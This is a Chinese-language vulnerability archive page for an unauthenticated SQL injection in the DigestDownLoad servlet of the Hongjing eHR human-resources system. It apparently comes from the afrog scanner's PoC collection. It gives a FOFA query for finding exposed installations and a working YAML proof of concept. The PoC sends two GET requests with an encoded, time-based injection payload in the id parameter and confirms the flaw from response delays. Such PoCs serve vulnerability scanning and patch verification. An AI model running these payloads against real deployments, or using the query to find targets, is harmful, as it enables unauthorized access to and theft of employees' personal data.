---
title: 'hongjing-ehr-digestdownLoad-sqli: 宏景人力资源管理系统DigestDownLoad-SQL注入漏洞'
cve: ''
severity: 高危
type: ''
vendor: 宏景
product: hongjing-ehr-digestdownLoad
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/hongjing-ehr-digestdownLoad-sqli.yaml
biupoc_url: https://poc.biu.life/ti/uvmojOH1U82Pyiil3Q3eYUDGsMnrkpxK3XdYUpPVDGC63tooZe0JMELlIkl6SFOrcjb_wSVAas7sVAm_CQjPs2gVYQYTUm_FD-VRzGNWBiKYJSp5_0rt3SYeqoFfRHlgCD0DVBQKbgTxayihCJVRLGs
references:
- https://mrxn.net/jswz/hjsoft-DigestDownLoad-sqli.html
- https://www.secevery.com/toBugInfo?id=1934933837777518594
- https://mrxn.net/tag/sql%E6%B3%A8%E5%85%A5/page/10
- https://github.com/Mr-xn/Penetration_Testing_POC/blob/master/README.md
---

# hongjing-ehr-digestdownLoad-sqli: 宏景人力资源管理系统DigestDownLoad-SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/uvmojOH1U82Pyiil3Q3eYUDGsMnrkpxK3XdYUpPVDGC63tooZe0JMELlIkl6SFOrcjb_wSVAas7sVAm_CQjPs2gVYQYTUm_FD-VRzGNWBiKYJSp5_0rt3SYeqoFfRHlgCD0DVBQKbgTxayihCJVRLGs) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：hongjing-ehr-digestdownLoad
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

宏景人力资源管理系统（eHR）是一款由宏景软件研发的系统。宏景人力资源管理系统的 DigestDownLoad 接口处存在SQL注入漏洞，未经过身份认证的远程攻击者可利用此漏洞执行任意SQL指令，从而窃取数据库敏感信息。fofa: app="HJSOFT-HCM"

## PoC

```yaml
id: hongjing-ehr-digestdownLoad-sqli

info:
  name: 宏景人力资源管理系统DigestDownLoad-SQL注入漏洞
  author: avic123
  severity: high
  verified: true
  description: |-
    宏景人力资源管理系统（eHR）是一款由宏景软件研发的系统。宏景人力资源管理系统的 DigestDownLoad 接口处存在SQL注入漏洞，未经过身份认证的远程攻击者可利用此漏洞执行任意SQL指令，从而窃取数据库敏感信息。
    fofa: app="HJSOFT-HCM"
  reference:
    - https://mrxn.net/jswz/hjsoft-DigestDownLoad-sqli.html
  tags: hongjing,ehr,sqli
  created: 2025/09/03

rules:
  r0:
    request:
      method: GET
      path: /servlet/DigestDownLoad?id=SPAATTP2HJFPAATTPJPAATTP2HJFPAATTPHNvno3W9Sm3WBgDEqPAATTP2HJFPAATTPWzCGPAATTP2HJBPAATTPS0TBXpcPpPAATTP2HJFPAATTP79l7h8PAATTP3HJDPAATTP
    expression: |
      response.status == 302 && response.latency <= 7000 &&  response.latency >= 5000

  r1:
    request:
      method: GET
      path: /servlet/DigestDownLoad?id=SPAATTP2HJFPAATTPJPAATTP2HJFPAATTPHNvno3W9Sm3WBgDEq07BiYzoLVdCov1D1RuNrUIPAATTP3HJDPAATTP
    expression: |
      response.status == 302 && response.latency <= 12000 &&  response.latency >= 10000

expression: r0() && r1()
```

独立文件：[`pocs/2025/2025_hongjing-ehr-digestdownload-sqli-宏景人力资源管理系统digestdownload-sql注入漏洞.yaml`](../../pocs/2025/2025_hongjing-ehr-digestdownload-sqli-宏景人力资源管理系统digestdownload-sql注入漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/hongjing-ehr-digestdownLoad-sqli.yaml
- https://mrxn.net/jswz/hjsoft-DigestDownLoad-sqli.html
- https://www.secevery.com/toBugInfo?id=1934933837777518594
- https://mrxn.net/tag/sql%E6%B3%A8%E5%85%A5/page/10
- https://github.com/Mr-xn/Penetration_Testing_POC/blob/master/README.md
